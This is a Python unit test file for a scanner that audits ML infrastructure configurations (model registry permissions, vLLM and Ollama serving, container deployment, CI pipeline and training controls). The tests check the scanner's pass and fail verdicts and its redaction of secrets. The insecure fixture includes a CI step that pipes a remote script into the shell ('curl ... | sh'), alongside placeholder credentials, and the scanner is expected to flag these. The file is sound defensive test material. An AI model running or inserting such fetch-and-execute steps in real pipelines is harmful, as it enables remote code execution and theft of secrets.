import copy
import json
import socket
import unittest
from unittest import mock

from engine.scanners import model_infrastructure
from tests.fixtures.native_security_fixtures import FakeRunContext


DIGEST = "a" * 64
COMMIT = "b" * 40


def secure_config():
    return {
        "mlflow": {
            "registry": {
                "observed": True,
                "permissions": {
                    "authentication_required": True,
                    "anonymous": [],
                    "default": ["read"],
                    "principals": [{"name": "model-ci", "permissions": ["read", "write"]}],
                },
                "versions": [{
                    "name": "fraud-model", "version": "7", "source": "s3://approved-models/fraud/7",
                    "run_id": "run-123", "content_sha256": DIGEST,
                }],
            }
        },
        "serving": [
            {
                "kind": "vllm",
                "config": {
                    "complete": True, "bind": "0.0.0.0:8000", "authentication_required": True,
                    "trust_remote_code": False, "disable_log_requests": True,
                    "allowed_origins": ["https://audit.internal"], "tls": {"enabled": True},
                    "max_num_seqs": 8,
                },
                "management_endpoints": [
                    {"path": "/admin/load", "exposure": "public", "authentication": "required",
                     "observed_unauthenticated": True, "status_code": 401},
                ],
            },
            {
                "kind": "ollama",
                "config": {
                    "complete": True, "bind": "127.0.0.1:11434", "authentication_required": False,
                    "origins": ["https://audit.internal"], "allow_unauthenticated_management": False,
                    "allow_model_delete": False, "max_concurrent_requests": 4,
                },
                "management_endpoints": [
                    {"path": "/api/delete", "exposure": "private", "authentication": "none"},
                ],
            },
        ],
        "deployment": {
            "image": f"registry.invalid/model-server@sha256:{DIGEST}",
            "security_context": {
                "privileged": False, "allow_privilege_escalation": False,
                "run_as_non_root": True, "read_only_root_filesystem": True,
                "capabilities": {"drop": ["ALL"]},
            },
            "host_network": False, "host_pid": False, "host_ipc": False,
            "automount_service_account_token": False,
            "resources": {"limits": {"cpu": "2", "memory": "8Gi"}},
            "env": {"PUBLIC_MODE": "audit"},
        },
        "pipeline": {
            "trigger": "push",
            "steps": [
                {"name": "checkout", "uses": f"actions/checkout@{COMMIT}"},
                {"name": "verify", "run": "python -c 'print(\"not executed\")'"},
            ],
            "controls": {"require_signed_artifacts": True, "require_deployment_approval": True},
        },
        "training": {
            "data_provenance_verified": True, "data_snapshot_digest": DIGEST,
            "reviewer_approval": True, "isolated_environment": True,
            "allow_network": False, "untrusted_code_enabled": False,
            "checkpoint_signing": True, "evaluation_gate": True,
        },
    }


def insecure_config():
    cfg = secure_config()
    registry = cfg["mlflow"]["registry"]
    registry["permissions"] = {
        "authentication_required": False, "anonymous": ["read", "write"], "default": ["write"],
        "principals": [{"name": "*", "permissions": ["admin"]}],
    }
    registry["versions"] = [{
        "name": "unverified", "version": "1",
        "source": "https://user:password@registry.invalid/model?access_token=do-not-persist",
        "signature": {"verified": False}, "signature_verified": False,
    }]
    cfg["serving"] = [{
        "kind": "vllm",
        "config": {
            "complete": False, "bind": "0.0.0.0", "authentication_required": False,
            "trust_remote_code": True, "disable_log_requests": False,
            "allowed_origins": ["*"], "allow_credentials": True,
            "allow_unauthenticated_management": True, "max_concurrent_requests": 0,
        },
        "management_endpoints": [
            {"path": "/admin/load", "exposure": "public", "authentication": "none"},
            {"path": "/admin/unload", "observed_unauthenticated": True, "status_code": 200},
        ],
    }]
    cfg["deployment"].update({
        "image": "registry.invalid/model-server:latest", "host_network": True,
        "env": {"API_KEY": "plaintext-must-not-persist"},
    })
    cfg["deployment"]["security_context"]["privileged"] = True
    cfg["pipeline"] = {
        "trigger": "pull_request_target", "checkout_untrusted_head": True,
        "steps": [{"uses": "actions/checkout@v4", "run": "curl https://x.invalid/x | sh", "secrets": "inherit"}],
        "controls": {"require_signed_artifacts": False, "require_deployment_approval": False},
    }
    cfg["training"].update({
        "data_provenance_verified": False, "reviewer_approval": False,
        "isolated_environment": False, "allow_network": True,
        "untrusted_code_enabled": True, "checkpoint_signing": False, "evaluation_gate": False,
    })
    return cfg


def make_rc(config):
    return FakeRunContext({"id": "model-target", "type": "model", "context": {"model_infrastructure": config}})


def by_id(checks):
    return {check["check_id"]: check for check in checks}


class ModelInfrastructureTests(unittest.IsolatedAsyncioTestCase):
    async def test_complete_secure_configuration_passes_all_supplied_controls(self):
        rc = make_rc(secure_config())
        checks = await model_infrastructure.run(rc)
        self.assertEqual(len(checks), 8, [check["check_id"] for check in checks])
        self.assertTrue(all(check["status"] == "pass" for check in checks),
                        {check["check_id"]: (check["status"], check.get("reason")) for check in checks})
        for check in checks:
            validation = check["evidence"]["validation"]
            self.assertTrue(validation["non_executing"])
            self.assertTrue(validation["deterministic"])
            self.assertEqual(validation["assessment"], "assessed")
            self.assertGreaterEqual(validation["confidence"], 0.95)
        self.assertFalse(rc.inventory["model_infrastructure"]["live_probing_performed"])
        self.assertFalse(rc.inventory["model_infrastructure"]["model_artifact_scan_modified"])

    async def test_insecure_configuration_fails_each_observable_control_and_sanitises_evidence(self):
        checks = await model_infrastructure.run(make_rc(insecure_config()))
        grouped = by_id(checks)
        self.assertTrue(all(check["status"] == "fail" for check in checks),
                        {key: (check["status"], check.get("reason")) for key, check in grouped.items()})
        self.assertEqual(grouped["MINFRA-MLFLOW-PERMISSIONS"]["severity"], "critical")
        self.assertEqual(grouped["MINFRA-SERVING:VLLM"]["severity"], "critical")
        self.assertEqual(grouped["MINFRA-DEPLOYMENT"]["severity"], "critical")
        self.assertEqual(grouped["MINFRA-PIPELINE"]["severity"], "critical")
        self.assertIn("provenance", grouped["MINFRA-MLFLOW-PROVENANCE"]["detail"])
        self.assertIn("network access", grouped["MINFRA-TRAINING-CONTROLS"]["detail"])

        serialised = json.dumps(checks, sort_keys=True)
        self.assertNotIn("plaintext-must-not-persist", serialised)
        self.assertNotIn("user:password", serialised)
        self.assertNotIn("access_token=do-not-persist", serialised)

    async def test_partial_or_unobservable_sections_are_unable_to_assess(self):
        cfg = {
            "mlflow": {"registry": {"observed": True, "permissions": {"anonymous": []}, "versions": []}},
            "serving": {"kind": "vllm", "config": {"trust_remote_code": False}},
            "deployment": {"image": f"registry.invalid/server@sha256:{DIGEST}"},
            "pipeline": {"controls": {}},
            "training": {"allow_network": False},
        }
        checks = await model_infrastructure.run(make_rc(cfg))
        self.assertTrue(all(check["status"] == "not_tested" for check in checks),
                        {check["check_id"]: (check["status"], check.get("detail")) for check in checks})
        self.assertTrue(all(check["evidence"]["validation"]["assessment"] == "unable_to_assess" for check in checks))
        self.assertTrue(all(check["evidence"]["validation"]["confidence"] == 0.0 for check in checks))

    async def test_missing_and_unsupported_interfaces_are_not_tested(self):
        checks = await model_infrastructure.run(make_rc({}))
        self.assertTrue(all(check["status"] == "not_tested" for check in checks))
        self.assertTrue(any("No management endpoint" in check.get("reason", "") for check in checks))

        checks = await model_infrastructure.run(make_rc({"serving": {"kind": "tensorrt", "config": {"complete": True}}}))
        serving = next(check for check in checks if check["check_id"].startswith("MINFRA-SERVING"))
        self.assertEqual(serving["status"], "not_tested")
        self.assertIn("vLLM or Ollama", serving["reason"])

    async def test_non_executing_inspection_does_not_open_paths_or_sockets(self):
        cfg = {
            "mlflow": {"path": r"C:\does-not-exist\mlflow.db"},
            "serving": {"kind": "vllm", "config": {"path": "/does/not/exist/vllm.json"}},
            "deployment": "/does/not/exist/deployment.yaml",
            "pipeline": "/does/not/exist/pipeline.yaml",
        }
        with mock.patch("builtins.open", side_effect=AssertionError("file I/O is forbidden")), \
                mock.patch.object(socket, "socket", side_effect=AssertionError("network I/O is forbidden")):
            checks = await model_infrastructure.run(make_rc(cfg))
        self.assertTrue(all(check["status"] == "not_tested" for check in checks))

    async def test_malformed_serving_entry_does_not_suppress_other_sections(self):
        cfg = secure_config()
        cfg["serving"] = [{"kind": "vllm", "config": "not-a-mapping"}, cfg["serving"][0]]
        checks = await model_infrastructure.run(make_rc(cfg))
        serving = [check for check in checks if check["check_id"].startswith("MINFRA-SERVING")]
        self.assertEqual([check["status"] for check in serving], ["not_tested", "pass"])
        self.assertEqual(by_id(checks)["MINFRA-DEPLOYMENT"]["status"], "pass")
        self.assertEqual(by_id(checks)["MINFRA-TRAINING-CONTROLS"]["status"], "pass")

    async def test_observed_auth_rejection_wins_and_redirect_is_inconclusive(self):
        cfg = {"management_endpoints": [
            {"path": "/admin", "exposure": "public", "authentication": "none",
             "observed_unauthenticated": True, "status_code": 403},
        ]}
        checks = by_id(await model_infrastructure.run(make_rc(cfg)))
        self.assertEqual(checks["MINFRA-MANAGEMENT-ENDPOINTS"]["status"], "pass")

        cfg["management_endpoints"] = [{"path": "/admin", "observed_unauthenticated": True, "status_code": 302}]
        checks = by_id(await model_infrastructure.run(make_rc(cfg)))
        self.assertEqual(checks["MINFRA-MANAGEMENT-ENDPOINTS"]["status"], "not_tested")

    async def test_duplicate_serving_kinds_have_independent_check_ids(self):
        cfg = secure_config()
        cfg["serving"] = [cfg["serving"][0], copy.deepcopy(cfg["serving"][0])]
        checks = await model_infrastructure.run(make_rc(cfg))
        serving_ids = [check["check_id"] for check in checks if check["check_id"].startswith("MINFRA-SERVING")]
        self.assertEqual(serving_ids, ["MINFRA-SERVING:VLLM", "MINFRA-SERVING:VLLM-2"])
        self.assertEqual(len(set(serving_ids)), 2)

    async def test_repeated_inspection_is_deterministic(self):
        cfg = secure_config()
        first = await model_infrastructure.run(make_rc(copy.deepcopy(cfg)))
        second = await model_infrastructure.run(make_rc(copy.deepcopy(cfg)))
        normalise = lambda checks: [(c["check_id"], c["status"], c.get("detail"), c.get("reason"), c["evidence"]) for c in checks]
        self.assertEqual(normalise(first), normalise(second))


if __name__ == "__main__":
    unittest.main()
